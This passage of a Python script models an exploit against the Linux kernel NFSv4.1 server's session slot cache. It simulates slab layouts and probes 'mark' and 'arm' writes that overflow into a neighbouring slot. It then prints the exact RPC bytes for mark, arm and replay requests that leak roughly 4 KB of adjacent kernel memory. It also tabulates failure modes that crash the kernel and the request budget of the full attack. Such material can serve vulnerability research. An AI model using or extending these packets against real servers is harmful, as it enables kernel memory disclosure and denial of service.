    adv["A2_free_chunk"] = {}
    for L in (0, 21, 24, 28, 29, 32, 64):
        b, a, regime, n = free_chunk_probe(L)
        adv["A2_free_chunk"]["L%d" % L] = dict(
            freeptr_before="%#x" % b, freeptr_after="%#x" % a,
            intact=(b == a), written=n, regime=regime)

    # A3: mark hit a live foreign slot -> one kfree landmine (cr_raw_principal)
    srv = build_session_like(rng, 42)
    prime_all(srv, Cnt())
    srv.write(0, MARK_L, mark_tag(MARK_L))
    victim = srv.succ(srv.slots[0])
    adv["A3_foreign_slot_landmine"] = dict(
        raw_principal="%#x" % victim.u64(CR_RAW),
        cr_principal="%#x" % victim.u64(CR_PRINC),
        targ_princ="%#x" % victim.u64(CR_TARG),
        gss_mech="%#x" % victim.u64(CR_GSS),
        group_info="%#x" % victim.u64(CR_GI),
        canonical=(victim.u64(CR_RAW) >> 47 in (0, 0x1FFFF)),
        verdict="free_svc_cred() kfree()s cr_raw_principal at session teardown "
                "-> oops; gi is safe, targ_princ/gss_mech stay 0")

    # A4: oracle A vs B vs the task's literal probe (fresh session per oracle:
    # oracle A repairs the mark, so the probes are not independent)
    def marked_session(L):
        s = build_session_like(random.Random(99), 42)
        prime_all(s, Cnt())
        s.write(0, L, mark_tag(L))
        m = s.succ(s.slots[0]).tag
        return s, m, (m + 1) % 42

    sA, mA, oA = marked_session(MARK_L)
    sB, mB, oB = marked_session(64)
    sB2, mB2, oB2 = marked_session(MARK_L)
    sC, mC, oC = marked_session(64)
    adv["A4_oracles"] = dict(
        Alite_marked=oracle_a(sA, mA, Cnt()), Alite_other=oracle_a(sA, oA, Cnt()),
        Bfull_marked=oracle_b(sB, mB, Cnt()), Bfull_other=oracle_b(sB, oB, Cnt()),
        Bfull_repair_then_again=dict(repair=oracle_a(sB, mB, Cnt()),
                                     second_B=oracle_b(sB, mB, Cnt())),
        B_lite_marked_broken_cred=oracle_b(sB2, mB2, Cnt()),
        literal_uid_probe_seq0=sC.probe(mC, 0, 0, cred=sC.cred_for(mC)).code,
        auth_null_probe_seq0=sC.probe(mC, 0, 0, cred=sC.auth_null()).code,
        Alite_auth_null_probe_seq1=sB2.probe(mB2, 1, 0, cred=sB2.auth_null()).code)

    # A5: primed with cachethis=1 (as experiments/perm_inst1.prime does)
    srv = build_session_like(rng, 42)
    prime_all(srv, Cnt(), cachethis=1)
    srv.write(0, MARK_L, mark_tag(MARK_L))
    m = srv.succ(srv.slots[0]).tag
    adv["A5_cachethis1_priming"] = dict(
        A_marked=oracle_a(srv, m, Cnt()), A_other=oracle_a(srv, m ^ 1, Cnt()),
        B_marked=oracle_b(srv, m, Cnt()),
        note="mark leaves flags alone, so priming flags decide oracle B")

    # A6: INUSE
    srv = build_session_like(rng, 42)
    prime_all(srv, Cnt())
    srv.write(0, MARK_L, mark_tag(MARK_L))
    m = srv.succ(srv.slots[0]).tag
    srv.slots[m].flags |= FLAG_INUSE
    adv["A6_inuse"] = dict(A=srv.probe(m, 1, 0).code, B=srv.probe(m, 0, 0,
                         cred=srv.auth_null()).code)

    # A7: stale mark (lost repair).  Round k marks Succ(w); if that probe is
    # lost, a later round's sweep sees two hits -> unambiguous anomaly.
    srv = build_session_like(rng, 42)
    prime_all(srv, Cnt())
    srv.write(0, MARK_L, mark_tag(MARK_L))
    m0 = srv.succ(srv.slots[0]).tag
    w2 = next(i for i in range(1, 42) if i != m0)     # do not write on the mark
    srv.write(w2, MARK_L, mark_tag(MARK_L))
    zeros = [i for i in range(42) if srv.probe(i, 1, 0).code == NFS_OK]
    adv["A7_stale_mark"] = dict(first=m0, second=srv.succ(srv.slots[w2]).tag,
                                zeros=zeros, detected=len(zeros) == 2)

    # A7b: a write on the *marked* slot consumes the mark (seqid 0 -> 1):
    # pipelining (write k+1 before sweeping k) silently loses marks.
    srv = build_session_like(random.Random(3), 42)
    prime_all(srv, Cnt())
    srv.write(0, MARK_L, mark_tag(MARK_L))
    m0 = srv.succ(srv.slots[0]).tag
    srv.write(m0, MARK_L, mark_tag(MARK_L))          # writer == the marked slot
    zeros = [i for i in range(42) if srv.probe(i, 1, 0).code == NFS_OK]
    adv["A7b_write_on_marked"] = dict(first_mark=m0, zeros=zeros,
                                      first_mark_survived=(m0 in zeros))

    # A8: replay preconditions after arming
    srv = build_session_like(rng, 42)
    prime_all(srv, Cnt())
    srv.write(0, 64, arm_tag())
    t = srv.succ(srv.slots[0]).tag
    adv["A8_replay_preconditions"] = dict(
        ok=srv.probe(t, 0, 1, cred=srv.auth_null()).code,
        cachethis0=srv.probe(t, 0, 0, cred=srv.auth_null()).code,
        wrong_seqid=srv.probe(t, 7, 1, cred=srv.auth_null()).code,
        auth_unix_cred=srv.probe(t, 0, 1, cred=srv.cred_for(t)).code,
        fields=res["sample"]["armed"])

    # A9: page-tail writer: Succ == page slack, not an object
    srv = build_session_like(rng, 42)
    tail = [i for i, x in enumerate(srv.slots) if (x.addr & 0xFFF) == 0xF60][0]
    prime_all(srv, Cnt())
    pg = srv.slots[tail].addr & ~0xFFF
    b4 = bytes(srv.slab.slack[pg])
    srv.write(tail, MARK_L, mark_tag(MARK_L))
    a21 = bytes(srv.slab.slack[pg])
    srv.write(tail, 64, arm_tag())
    a64 = bytes(srv.slab.slack[pg])
    adv["A9_tail"] = dict(succ_is_object=srv.succ(srv.slots[tail]) is not None,
                          slack_after_mark=a21.hex(), slack_after_arm=a64.hex(),
                          changed_mark=sum(x != y for x, y in zip(b4, a21)),
                          changed_arm=sum(x != y for x, y in zip(b4, a64)),
                          spill_bytes_next_page=len(srv.slab.spill),
                          spill_head="".join("%02x" % v for _, v in
                                             sorted(srv.slab.spill.items())[:11]))

    res["adversarial"] = adv
    return res


def build_session_like(rng, n):
    return Server(layout_full(rng, n), n)


# ---------------------------------------------------------------------------
# 7. RPC bytes
# ---------------------------------------------------------------------------
def rpc_call(xid, body, auth_null=True, cred=None):
    if auth_null:
        cf = struct.pack(">II", 0, 0)
    else:
        uid, gid, name, gids = cred
        cb = (struct.pack(">I", 0) + struct.pack(">I", len(name)) + name
              + b"\x00" * (-len(name) % 4) + struct.pack(">II", uid, gid)
              + struct.pack(">I", len(gids))
              + b"".join(struct.pack(">I", g) for g in gids))
        cf = struct.pack(">II", 1, len(cb)) + cb
    return (struct.pack(">IIIII", xid, 0, 2, 100003, 4) + struct.pack(">I", 1)
            + cf + struct.pack(">II", 0, 0) + body)


def compound(tag, ops, minor=1):
    return (struct.pack(">I", len(tag)) + tag + b"\x00" * (-len(tag) % 4)
            + struct.pack(">II", minor, len(ops)) + b"".join(ops))


def seq_op(sid, seqid, slot, cachethis):
    return struct.pack(">I", 53) + sid + struct.pack(">IIII", seqid, slot, 0, cachethis)


def show(buf, spans):
    for name, s, e in spans:
        print("  %-19s [%3d,%3d)  %s" % (name, s, e, buf[s:e].hex()))


# ---------------------------------------------------------------------------
# 8. main
# ---------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--perms", type=int, default=500)
    ap.add_argument("--n84", type=int, default=200)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    facts = check_maps()
    if not args.json:
        print("=" * 78)
        print("FACTS  sizeof(nfsd4_slot)=72 sl_data@0x47 ; slot_bytes(%d)=%d -> "
              "kmalloc-96, %d obj/page, 0x%02X B slack @0x%03X"
              % (MAXRESP_CACHED, SLOT_BYTES, PER_PAGE, PAGE_SLACK_LEN, PAGE_SLACK_OFF))
        print("restrict_buflen at buf->len=36+L, room=%d-(36+L) -> three regimes:"
              % MAXRESP_CACHED)
        print("  L<=%d   no OOB (data_offset set, sl_datalen=0)" % L_CLEAN_MAX)
        print("  %d..%d  SEQ_BODY reserve fails -> truncate to 44+L (payload ends "
              "with opnum/status)" % (L_MARK_MIN, L_REGIME2_MAX))
        print("  >=%d    op-header reserve fails -> 36+L (no op at all)"
              % (L_REGIME2_MAX + 1))
        dump_hypothetical_L0()
        dump_map(MARK_L, "MINIMAL REACHABLE MARK", mark_tag(MARK_L))
        dump_map(64, "FULL ARM", arm_tag())

    res = run_model_check(args.perms, args.n84)

    if not args.json:
        f, g = res["full42"], res["full84"]
        print("\n" + "=" * 78)
        print("MODEL CHECK (compiled state machine)")
        print("42 slots/1 page/%d perms: exact=%d/%d t@0xF60=%d/%d leaks=%d/%d "
              "anomalies=%d" % (f["perms"], f["exact_recovery"], f["perms"],
                                f["t_found"], f["perms"], f["leaks_ok"],
                                f["perms"], f["anomalies"]))
        print("  coverage in-session Succ: mean %.4f min %.4f max %.4f"
              % (f["coverage_mean"], f["coverage_min"], f["coverage_max"]))
        print("  blob residue: %d/%d runs, dirty slack: %d/%d"
              % (f["residue_runs"], f["perms"], f["slack_dirty_runs"], f["perms"]))
        print("  requests: prime 42 | map %.1f (N(N+1)=%d) | optimised %.1f | "
              "aimed %.1f (min %d max %d)"
              % (f["req_full_map_mean"], f["req_full_map_formula"],
                 f["req_opt_map_mean"], f["req_aimed_mean"], f["req_aimed_min"],
                 f["req_aimed_max"]))
        print("84 slots/2 pages/%d perms: ok=%d anomalies=%d, optimised map %.1f "
              "(N(N+1)=%d)" % (g["perms"], g["ok"], g["anomalies"],
                               g["req_opt_map_mean"], g["req_full_map_formula"]))
        print("\ncoverage vs page sharing (42 slots, 120 layouts):")
        for k in sorted(res["shared"], reverse=True):
            v = res["shared"][k]
            print("  p(ours)=%s coverage=%.3f P(42-chain)=%.2f P(t@0xF60)=%.2f"
                  % (k, v["coverage"], v["p_t"], v["p_t_f60"]))
        print("\nadversarial:")
        for k, v in res["adversarial"].items():
            print("  %-26s %s" % (k, json.dumps(v, default=str)))
        print("\nsample: t=%d %s chain=%d armed=%s"
              % (res["sample"]["t"], res["sample"]["t_addr"],
                 res["sample"]["chain"], json.dumps(res["sample"]["armed"])))
        print("blob[0:128] = %s" % res["sample"]["blob_hex"])

    sid = bytes.fromhex("ddf8096bb3c898200100000000000000")
    arm = rpc_call(0x5A5A0101, compound(arm_tag(), [seq_op(sid, 2, 17, 1)]))
    rep = rpc_call(0x5A5A0102, compound(b"", [seq_op(sid, 0, 25, 1)]))
    mark = rpc_call(0x5A5A0100, compound(mark_tag(MARK_L), [seq_op(sid, 2, 17, 1)]))
    if not args.json:
        print("\n" + "=" * 78)
        print("EXACT BYTES  mark: w=17 seqid=2 cachethis=1 tag=28 B AUTH_NULL "
              "len=%d" % len(mark))
        show(mark, [("rpc hdr", 0, 24), ("cred NULL", 24, 32), ("verf", 32, 40),
                    ("taglen", 40, 44), ("tag[0:8]", 44, 52),
                    ("tag[8:28]", 52, 72), ("minor", 72, 76), ("numops", 76, 80),
                    ("opnum", 80, 84), ("sessionid", 84, 100), ("seqid", 100, 104),
                    ("slotid", 104, 108), ("cachethis", 112, 116)])
        print("EXACT BYTES  arm: w=17 seqid=2 cachethis=1 tag=64 B AUTH_NULL "
              "len=%d" % len(arm))
        show(arm, [("rpc hdr", 0, 24), ("cred NULL", 24, 32), ("verf", 32, 40),
                   ("taglen", 40, 44), ("tag[0:8]", 44, 52),
                   ("tag[56:64]", 100, 108), ("minor", 108, 112),
                   ("numops", 112, 116), ("opnum", 116, 120),
                   ("sessionid", 120, 136), ("seqid", 136, 140),
                   ("slotid", 140, 144), ("highest", 144, 148),
                   ("cachethis", 148, 152)])
        print("EXACT BYTES  replay: t=25 seqid=0 cachethis=1 AUTH_NULL 1 op len=%d"
              % len(rep))
        show(rep, [("rpc hdr", 0, 24), ("cred NULL", 24, 32), ("verf", 32, 40),
                   ("taglen", 40, 44), ("minor", 44, 48), ("numops", 48, 52),
                   ("opnum", 52, 56), ("sessionid", 56, 72), ("seqid", 72, 76),
                   ("slotid", 76, 80), ("highest", 80, 84), ("cachethis", 84, 88)])
        print("  arm reply  : compound status 0, numres 1, ZERO op bytes, 100 B")
        print("  replay op status = forged sl_status = 0x00400000 (taglen bleeds "
              "into 0x04..0x06) -> not a valid nfserr")
        print("  replay reply: SEQUENCE(36 B) + 4 B len(4096) + 4096 B; blob = "
              "[0,4)=00 00 00 01 | [4,25)=stale | [25,89)=page slack | "
              "[89,4096)=next page (4007 B)")
        print("""
FAILURE MODES (all reproduced by the model above)
  F1  L=0 mark impossible            any tag L<=20 encodes fully, sl_datalen=0 (A1)
  F2  mark on a free chunk           L>=29 overwrites the 0x30 freelist ptr (A2) -> recon must use L<=28
  F3  mark on a foreign live slot    cr_raw_principal/cr_principal become garbage (A3); the owner's
                                     session teardown kfree()s them -> oops (delayed, not immediate)
  F4  short mark breaks same_creds   A4: L=28 mark -> Oracle B answers 10063; 10076 needs L>=64
  F5  INUSE neighbour                A6: Oracle A blind (10063), Oracle B shows 10008 -> retry/back-off
  F6  stale mark (lost repair)       A7: two hits in the next sweep -> drain, then redo the round
  F7  page-tail writer               A9: Succ == 0x40 B page slack, not an object; L=64 spills 11 B
                                     into the next page (measured in the model: spill=11)
  F8  shared page                    P(42-chain) collapses (table above) -> t unprovable; abort or
                                     create another session until a full page appears
  F9  arm on a free chunk            L=64 corrupts the freelist -> only arm after the hit was observed
  F10 replay rejected                A8: cachethis=0 / wrong seqid / AUTH_UNIX cred -> 10063
  F11 malformed write reply          regime>=2 reply carries no (or a truncated) op: never parse it
  F12 armed slot's gi is the RO IDT  DESTROY of that session faults in put_group_info -> never destroy

REQUEST BUDGET
  setup                 EXCHANGE_ID + CREATE_SESSION                2
  prime N slots         N (AUTH_UNIX uid=5000+i, cachethis=0)      N
  exhaustive map        N writes + N sweeps x N probes            N(N+1)
                          42 slots -> 1806 ; 84 slots -> 7140
  optimised map         probe only unassigned, stop on first hit   ~%.0f / ~%.0f
  aimed preimage of t   1 mark + 1 probe of t per candidate        ~N (2*N worst)
  arm t (L=64)          1                                          1
  replay t              1                                          1
  total (42, aimed)     N + ~N + 3                                ~87
  total (42, proven t)  N + optimised map + 3                     ~647
""" % (res["full42"]["req_opt_map_mean"], res["full84"]["req_opt_map_mean"]))

    print("\nJSON " + json.dumps(dict(facts=facts, full42=res["full42"],
                                      full84=res["full84"], shared=res["shared"],
                                      adversarial=res["adversarial"],
                                      sample=res["sample"]), default=str))


if __name__ == "__main__":
    main()
